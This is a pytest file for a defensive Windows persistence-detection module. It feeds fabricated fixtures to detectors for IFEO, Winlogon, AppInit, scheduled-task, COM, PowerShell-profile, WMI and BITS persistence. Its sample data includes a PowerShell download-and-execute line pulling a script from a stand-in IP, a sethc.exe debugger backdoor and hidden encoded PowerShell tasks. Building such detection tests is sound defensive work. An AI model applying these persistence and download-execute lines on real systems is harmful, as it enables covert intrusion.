import sys
from pathlib import Path

PROJECT_ROOT = Path(__file__).resolve().parent.parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from backend.modules import persistence_hunt  # noqa: E402


def test_ifeo_debugger_and_silent_process_exit():
    ifeo_data = {
        "sethc.exe": {
            "Debugger": r"C:\Windows\System32\cmd.exe",
            "GlobalFlag": 0x200,
        },
        "benign.exe": {
            "GlobalFlag": 0x0,
        },
    }
    silent_exit_data = {
        "notepad.exe": r"C:\Users\Alice\AppData\Local\Temp\evil_monitor.exe",
    }

    findings, entries = persistence_hunt.check_ifeo_and_silent_process_exit(
        ifeo_data=ifeo_data,
        silent_exit_data=silent_exit_data,
    )
    assert len(findings) == 3
    assert len(entries) == 3
    for f in findings:
        assert f.severity == "High"
        assert f.category == "Persistence (IFEO)"
        assert "T1546.012" in f.mitre_techniques

    reasons = " ".join(f.reason for f in findings)
    assert "sethc.exe" in reasons
    assert "GlobalFlag 0x200" in reasons
    assert "MonitorProcess" in reasons


def test_winlogon_hijacking_tampered_vs_clean():
    clean_snap = {
        "hklm_shell": "explorer.exe",
        "hklm_userinit": r"C:\Windows\system32\userinit.exe,",
        "hklm_notify": {},
        "hkcu_shell": None,
        "hkcu_userinit": None,
    }
    clean_findings, clean_entries = persistence_hunt.check_winlogon_hijacking(clean_snap)
    assert clean_findings == []
    assert clean_entries == []

    tampered_snap = {
        "hklm_shell": r"explorer.exe, C:\Users\Bob\AppData\Local\Temp\backdoor.exe",
        "hklm_userinit": r"C:\Windows\system32\userinit.exe, C:\Users\Public\implant.exe",
        "hklm_notify": {"EvilNotify": r"C:\ProgramData\evil_notify.dll"},
        "hkcu_shell": r"cmd.exe /c C:\Users\Public\run.bat",
        "hkcu_userinit": None,
    }
    findings, entries = persistence_hunt.check_winlogon_hijacking(tampered_snap)
    assert len(findings) == 4
    assert len(entries) == 4
    for f in findings:
        assert f.severity == "High"
        assert f.category == "Persistence (Winlogon)"
        assert "T1547.004" in f.mitre_techniques


def test_appinit_and_appcert_dlls():
    dll_data = {
        "appinit_entries": [
            {
                "registry_path": r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows",
                "appinit_dlls": r"C:\Users\Public\inject.dll",
                "load_appinit_dlls": 1,
            }
        ],
        "appcert_dlls": {
            "EvilCert": r"C:\Windows\Temp\cert_hook.dll",
        },
    }
    findings, entries = persistence_hunt.check_appinit_and_appcert_dlls(dll_data)
    assert len(findings) == 2
    assert len(entries) == 2
    for f in findings:
        assert f.severity == "High"
        assert f.category == "Persistence (DLL Injection)"
        assert "T1546.010" in f.mitre_techniques
    assert any("LoadAppInit_DLLs=1" in f.evidence for f in findings)
    assert any("AppCertDlls" in f.evidence for f in findings)


def test_scheduled_tasks_xml_catches_malicious_and_ignores_clean_ms(tmp_path):
    ms_dir = tmp_path / "Microsoft" / "Windows" / "Maintenance"
    ms_dir.mkdir(parents=True)
    clean_xml = """<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Actions Context="Author">
    <Exec>
      <Command>%windir%\\system32\\sc.exe</Command>
      <Arguments>start wuauserv</Arguments>
    </Exec>
  </Actions>
</Task>"""
    (ms_dir / "CleanTask").write_bytes(clean_xml.encode("utf-16"))

    evil_ps_xml = """<?xml version="1.0" encoding="UTF-8"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Actions Context="Author">
    <Exec>
      <Command>powershell.exe</Command>
      <Arguments>-w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAA=</Arguments>
    </Exec>
  </Actions>
</Task>"""
    (tmp_path / "UpdaterSync").write_text(evil_ps_xml, encoding="utf-8")

    evil_temp_xml = """<?xml version="1.0" encoding="UTF-8"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Actions Context="Author">
    <Exec>
      <Command>C:\\Users\\Public\\beacon.exe</Command>
      <Arguments>--silent</Arguments>
    </Exec>
  </Actions>
</Task>"""
    (tmp_path / "TempBeacon").write_text(evil_temp_xml, encoding="utf-8")

    findings, entries = persistence_hunt.check_scheduled_tasks_xml(tasks_root=str(tmp_path))
    assert len(findings) == 2
    assert len(entries) == 2
    names = {f.process_name for f in findings}
    assert names == {"UpdaterSync", "TempBeacon"}
    assert "CleanTask" not in names
    for f in findings:
        assert f.severity == "High"
        assert f.category == "Persistence (Scheduled Task)"
        assert "T1053.005" in f.mitre_techniques


def test_hkcu_com_hijacking_flags_malicious_and_ignores_benign_apps():
    com_entries = [
        # Malicious: Temp DLL
        {
            "clsid": "{11111111-1111-1111-1111-111111111111}",
            "server_type": "InprocServer32",
            "target": r"C:\Users\Alice\AppData\Local\Temp\evil_com.dll",
        },
        # Malicious: scrobj.dll scriptlet
        {
            "clsid": "{22222222-2222-2222-2222-222222222222}",
            "server_type": "InprocServer32",
            "target": r"C:\Windows\System32\scrobj.dll",
        },
        # Malicious: AppData .sct script
        {
            "clsid": "{33333333-3333-3333-3333-333333333333}",
            "server_type": "LocalServer32",
            "target": r"C:\Users\Alice\AppData\Roaming\helper.vbs",
        },
        # Benign: Teams / OneDrive / VSCode
        {
            "clsid": "{44444444-4444-4444-4444-444444444444}",
            "server_type": "InprocServer32",
            "target": r"C:\Users\Alice\AppData\Local\Microsoft\OneDrive\24.100\FileSyncShell64.dll",
        },
        {
            "clsid": "{55555555-5555-5555-5555-555555555555}",
            "server_type": "LocalServer32",
            "target": r"C:\Users\Alice\AppData\Local\Programs\Microsoft VS Code\Code.exe",
        },
    ]

    findings, entries = persistence_hunt.check_hkcu_com_hijacking(com_entries)
    assert len(findings) == 3
    assert len(entries) == 3
    flagged_clsids = {f.process_name for f in findings}
    assert flagged_clsids == {
        "{11111111-1111-1111-1111-111111111111}",
        "{22222222-2222-2222-2222-222222222222}",
        "{33333333-3333-3333-3333-333333333333}",
    }
    for f in findings:
        assert f.severity == "High"
        assert f.category == "Persistence (COM Hijack)"
        assert "T1546.015" in f.mitre_techniques


def test_powershell_profile_backdoor(tmp_path):
    clean_prof = tmp_path / "clean_profile.ps1"
    clean_prof.write_text("Set-Alias ll Get-ChildItem\nImport-Module posh-git\n", encoding="utf-8")

    evil_prof = tmp_path / "Microsoft.PowerShell_profile.ps1"
    evil_prof.write_text(
        "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.10/stage.ps1')\n",
        encoding="utf-8",
    )

    findings, entries = persistence_hunt.check_powershell_profiles([str(clean_prof), str(evil_prof)])
    assert len(findings) == 1
    assert len(entries) == 1
    assert findings[0].severity == "High"
    assert findings[0].category == "Persistence (PS Profile)"
    assert "T1546.013" in findings[0].mitre_techniques
    assert "IEX" in findings[0].evidence
    assert "DownloadString" in findings[0].evidence


def test_logon_script_and_active_setup():
    logon_data = {
        "userinit_mpr_logon_script": r"C:\Users\Public\logon_persist.bat",
        "active_setup_entries": [
            {
                "hive": "HKLM",
                "component": "{BENIGN-COMP}",
                "stub_path": r"C:\Windows\System32\regsvr32.exe /s /n /i:U shell32.dll",
            },
            {
                "hive": "HKCU",
                "component": "{EVIL-ACTIVE-SETUP}",
                "stub_path": r"powershell.exe -w hidden -File C:\Users\Alice\AppData\Local\Temp\as.ps1",
            },
        ],
    }

    findings, entries = persistence_hunt.check_logon_script_and_active_setup(logon_data)
    assert len(findings) == 2
    assert len(entries) == 2
    mitres = {t for f in findings for t in f.mitre_techniques}
    assert "T1037.001" in mitres
    assert "T1547.014" in mitres
    for f in findings:
        assert f.category == "Persistence (Logon / Active Setup)"
        assert f.severity == "High"


def test_system_dll_persistence_netsh_print_monitors_time_providers():
    sys_dll_data = {
        "netsh_helpers": {
            "ifmon": "ifmon.dll",
            "wlancfg": "wlancfg.dll",
            "evil_helper": r"C:\Users\Public\evil_netsh.dll",
        },
        "print_monitors": {
            "Standard TCP/IP Port": "tcpmon.dll",
            "EvilMonitor": r"C:\Users\Alice\AppData\Local\Temp\evil_mon.dll",
        },
        "time_providers": {
            "NtpClient": r"%systemroot%\system32\w32time.dll",
            "VMICTimeProvider": r"%SystemRoot%\System32\vmictimeprovider.dll",
            "EvilTime": r"C:\ProgramData\evil_time.dll",
        },
    }

    findings, entries = persistence_hunt.check_system_dll_persistence(sys_dll_data)
    assert len(findings) == 3
    assert len(entries) == 3
    mitres = {t for f in findings for t in f.mitre_techniques}
    assert mitres == {"T1546.007", "T1547.010", "T1547.003"}
    for f in findings:
        assert f.severity == "High"
        assert f.category == "Persistence (System DLL)"


def test_wmi_and_bits_with_redacted_path_masking(monkeypatch):
    fake_wmi = {
        "CommandLineConsumers": [
            {
                "Name": "EvilWMIConsumer",
                "ExecutablePath": r"C:\Users\VictimAlice\AppData\Local\Temp\wmi_beacon.exe",
                "CommandLineTemplate": r"C:\Users\VictimAlice\AppData\Local\Temp\wmi_beacon.exe --run",
            }
        ],
        "ActiveScriptConsumers": [],
        "Bindings": [
            {
                "Filter": 'SCM Event Log Filter',
                "Consumer": 'NTEventLogEventConsumer.Name="SCM Event Log Consumer"',
            }
        ],
    }
    fake_bits = [
        {
            "JobId": "{AAAA-BBBB}",
            "DisplayName": "WindowsUpdateSync",
            "JobState": "Suspended",
            "NotifyCmdLine": r"C:\Users\VictimAlice\AppData\Local\Temp\bits_dropper.exe",
            "FileList": [
                {
                    "RemoteName": "http://198.51.100.77/stage2.bin",
                    "LocalName": r"C:\Users\VictimAlice\AppData\Local\Temp\stage2.bin",
                }
            ],
        }
    ]

    wmi_findings, _ = persistence_hunt.check_wmi_event_subscriptions(fake_wmi)
    assert len(wmi_findings) == 1
    assert wmi_findings[0].category == "Persistence (WMI)"
    assert "T1546.003" in wmi_findings[0].mitre_techniques

    bits_findings, _ = persistence_hunt.check_bits_jobs(fake_bits)
    assert len(bits_findings) == 1
    assert bits_findings[0].category == "Persistence (BITS Job)"
    assert bits_findings[0].severity == "High"
    assert "T1197" in bits_findings[0].mitre_techniques

    # Verify inspect_advanced_persistence aggregates all 10 vectors & masks C:\Users\<REDACTED>\
    monkeypatch.setattr(persistence_hunt, "check_ifeo_and_silent_process_exit", lambda: ([], []))
    monkeypatch.setattr(persistence_hunt, "check_winlogon_hijacking", lambda: ([], []))
    monkeypatch.setattr(persistence_hunt, "check_appinit_and_appcert_dlls", lambda: ([], []))
    monkeypatch.setattr(persistence_hunt, "check_scheduled_tasks_xml", lambda: ([], []))
    monkeypatch.setattr(persistence_hunt, "check_hkcu_com_hijacking", lambda: ([], []))
    monkeypatch.setattr(persistence_hunt, "check_powershell_profiles", lambda: ([], []))
    monkeypatch.setattr(persistence_hunt, "check_logon_script_and_active_setup", lambda: ([], []))
    monkeypatch.setattr(persistence_hunt, "check_system_dll_persistence", lambda: ([], []))
    monkeypatch.setattr(persistence_hunt, "check_wmi_event_subscriptions", lambda: (wmi_findings, []))
    monkeypatch.setattr(persistence_hunt, "check_bits_jobs", lambda: (bits_findings, []))

    full_res = persistence_hunt.inspect_advanced_persistence()
    assert full_res["summary"]["vectors_checked"] == 10
    assert full_res["summary"]["total_findings"] == 2
    assert full_res["summary"]["high_risk_count"] == 2
    assert full_res["summary"]["counts_by_vector"]["wmi_subscriptions"] == 1
    assert full_res["summary"]["counts_by_vector"]["bits_jobs"] == 1
    assert "VictimAlice" not in str(full_res)
    assert r"C:\Users\<REDACTED>\AppData\Local\Temp\wmi_beacon.exe" in full_res["vectors"]["wmi_subscriptions"][0]["evidence"]
    assert r"C:\Users\<REDACTED>\AppData\Local\Temp\bits_dropper.exe" in full_res["vectors"]["bits_jobs"][0]["evidence"]
